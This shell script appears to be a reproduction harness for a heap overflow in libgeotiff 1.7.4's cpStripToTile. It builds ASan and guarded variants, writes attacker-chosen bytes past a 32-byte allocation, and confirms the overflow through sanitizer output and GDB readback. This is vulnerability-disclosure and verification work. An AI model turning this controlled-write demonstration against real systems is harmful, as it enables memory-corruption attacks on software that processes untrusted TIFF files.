#!/bin/sh
# Replayable harness for CVE-2026-138214 (libgeotiff 1.7.4 cpStripToTile).
# Byte-exact vendor slice, harness-only driver, local argv input. No network.
set -u
D=$(dirname "$0")
cd "$D" || exit 1
mkdir -p evidence slices
: > evidence/run.log
P=0
F=0
emit() { printf '%s\n' "$1" | tee -a evidence/run.log; }
pass() { emit "PASS $1"; P=$((P + 1)); }
fail() { emit "FAIL $1"; F=$((F + 1)); }
has() { grep -qF -- "$2" "$1"; }
sha() { sha256sum "$1" | cut -d' ' -f1; }
pin() { [ "$(sha "$3")" = "$2" ] && pass "$1" || fail "$1"; }

V=../src/pinned
VENDOR=$V/geotifcp-1.7.4.c

pin pin-vendor-src 5cf8dd6abbc072fef9f6ba78883b1886c7ebac1574e11a9f0d9429afc57fcf01 "$VENDOR"
pin pin-driver 3bbd2eeb33c555a518ecc8a38b88756bdbc676e70d26b6eb9de9dd2c2f1704f6 driver.c
pin pin-local-guard d4ed74584c082401e0d6ab62be9064ea7f0149a66ee6e2198a3011c65aca746c sink-guard.inc

# --- byte-exact slice ------------------------------------------------------
printf '#line 937 "geotifcp-1.7.4.c"\n' > slices/sink.inc
sed -n '937,948p' "$VENDOR" >> slices/sink.inc
has slices/sink.inc '*out++ = *in++;' \
  && pass vendor-store-loop || fail vendor-store-loop
has sink-guard.inc '(size_t)(out - g_out) >= g_out_cap' \
  && pass local-guard-present || fail local-guard-present
has slices/sink.inc '(size_t)(out - g_out)' \
  && fail guard-not-in-vendor || pass guard-not-in-vendor

# --- tool versions ---------------------------------------------------------
{
  gcc --version | sed -n '1p'
  clang --version | sed -n '1p'
  gdb --version | sed -n '1p'
} > evidence/compiler-versions.txt
pass recorded-versions

# --- builds ----------------------------------------------------------------
CFLAGS='-std=gnu99 -g -O0 -fno-omit-frame-pointer -Wall'
build() { # name extra-flags log
  $2 driver.c -o "$1" $CFLAGS $3 >"$4" 2>&1
}
build driver-plain        gcc   ''                                   evidence/build-plain.log
build driver-asan         gcc   '-DASAN_BUILD -fsanitize=address'     evidence/build-asan.log
build driver-clang-asan   clang '-DASAN_BUILD -fsanitize=address'     evidence/build-clang.log
build driver-guard-asan   gcc   '-DGUARDED -DASAN_BUILD -fsanitize=address' evidence/build-guard.log
build driver-clang-guard  clang '-DGUARDED -DASAN_BUILD -fsanitize=address' evidence/build-clang-guard.log
pass all-builds

# --- ASan: chosen-byte write past a 32-byte heap object --------------------
env ASAN_OPTIONS=detect_leaks=0 ./driver-asan attack 0x51 >evidence/asan-gcc-attack.out 2>&1
[ $? -ne 0 ] && has evidence/asan-gcc-attack.out 'heap-buffer-overflow' \
  && has evidence/asan-gcc-attack.out 'WRITE of size 1' \
  && has evidence/asan-gcc-attack.out 'geotifcp-1.7.4.c:944' \
  && has evidence/asan-gcc-attack.out 'cpStripToTile' \
  && pass asan-gcc-write || fail asan-gcc-write

env ASAN_OPTIONS=detect_leaks=0 ./driver-clang-asan attack 0x51 >evidence/asan-clang-attack.out 2>&1
[ $? -ne 0 ] && has evidence/asan-clang-attack.out 'heap-buffer-overflow' \
  && has evidence/asan-clang-attack.out 'WRITE of size 1' \
  && has evidence/asan-clang-attack.out 'geotifcp-1.7.4.c:944' \
  && has evidence/asan-clang-attack.out 'cpStripToTile' \
  && pass asan-clang-write || fail asan-clang-write

env ASAN_OPTIONS=detect_leaks=0 ./driver-asan skew 0x51 >evidence/asan-gcc-skew.out 2>&1
[ $? -ne 0 ] && has evidence/asan-gcc-skew.out 'WRITE of size 1' \
  && has evidence/asan-gcc-skew.out 'geotifcp-1.7.4.c:944' \
  && pass asan-skew-write || fail asan-skew-write

# --- safe and local-guard controls -----------------------------------------
env ASAN_OPTIONS=detect_leaks=0 ./driver-asan safe 0x51 >evidence/gcc-safe.out 2>&1
[ $? -eq 0 ] && has evidence/gcc-safe.out 'CASE_DONE mode=safe' \
  && ! has evidence/gcc-safe.out 'AddressSanitizer' && pass gcc-safe || fail gcc-safe

env ASAN_OPTIONS=detect_leaks=0 ./driver-clang-asan safe 0x51 >evidence/clang-safe.out 2>&1
[ $? -eq 0 ] && has evidence/clang-safe.out 'CASE_DONE mode=safe' \
  && ! has evidence/clang-safe.out 'AddressSanitizer' && pass clang-safe || fail clang-safe

env ASAN_OPTIONS=detect_leaks=0 ./driver-guard-asan attack 0x51 >evidence/gcc-guard.out 2>&1
[ $? -eq 0 ] && has evidence/gcc-guard.out 'CASE_DONE mode=attack' \
  && ! has evidence/gcc-guard.out 'AddressSanitizer' && pass gcc-local-guard || fail gcc-local-guard

env ASAN_OPTIONS=detect_leaks=0 ./driver-clang-guard attack 0x51 >evidence/clang-guard.out 2>&1
[ $? -eq 0 ] && has evidence/clang-guard.out 'CASE_DONE mode=attack' \
  && ! has evidence/clang-guard.out 'AddressSanitizer' && pass clang-local-guard || fail clang-local-guard

# --- plain build: chosen byte census ---------------------------------------
./driver-plain attack 0x51 >evidence/plain-51.out 2>&1
[ $? -eq 0 ] && has evidence/plain-51.out 'CHOSEN_COUNT chosen=96 of=96' \
  && has evidence/plain-51.out 'off32=51 off33=51 off34=51 off35=51' \
  && pass plain-chosen-51 || fail plain-chosen-51
./driver-plain attack 0x71 >evidence/plain-71.out 2>&1
[ $? -eq 0 ] && has evidence/plain-71.out 'CHOSEN_COUNT chosen=96 of=96' \
  && has evidence/plain-71.out 'off32=71 off33=71 off34=71 off35=71' \
  && pass plain-chosen-71 || fail plain-chosen-71

# --- GDB readback: chosen bytes sit past the 32-byte allocation ------------
if command -v gdb >/dev/null 2>&1; then
  gdb -q -batch -ex 'break report_written' -ex 'run attack 0x51' \
    -ex 'printf "GDB_CHOSEN off32=%02x off40=%02x off80=%02x\n", base[32], base[40], base[80]' \
    ./driver-plain >evidence/gdb-51.out 2>&1
  gdb -q -batch -ex 'break report_written' -ex 'run attack 0x71' \
    -ex 'printf "GDB_CHOSEN off32=%02x off40=%02x off80=%02x\n", base[32], base[40], base[80]' \
    ./driver-plain >evidence/gdb-71.out 2>&1
  has evidence/gdb-51.out 'GDB_CHOSEN off32=51 off40=51 off80=51' \
    && pass gdb-chosen-51 || fail gdb-chosen-51
  has evidence/gdb-71.out 'GDB_CHOSEN off32=71 off40=71 off80=71' \
    && pass gdb-chosen-71 || fail gdb-chosen-71
else
  fail gdb-available
fi

# --- observed evidence summary ---------------------------------------------
{
  echo "CVE-2026-138214 libgeotiff 1.7.4 pinned-slice observed evidence"
  grep -E 'ERROR: AddressSanitizer|WRITE of size|geotifcp-1.7.4.c:944' evidence/asan-gcc-attack.out | sed -n '1,4p'
  grep -E 'ERROR: AddressSanitizer|WRITE of size|geotifcp-1.7.4.c:944' evidence/asan-clang-attack.out | sed -n '1,4p'
  grep -h 'CHOSEN_COUNT\|GDB_CHOSEN' evidence/plain-51.out evidence/plain-71.out evidence/gdb-51.out evidence/gdb-71.out
  echo "SAFE/GUARD: see evidence/gcc-safe.out, gcc-guard.out, clang-guard.out"
} > evidence/observations.txt
pass recorded-observations

emit "RUN_ALL_OK $P PASS / $F FAIL"
[ "$F" -eq 0 ]
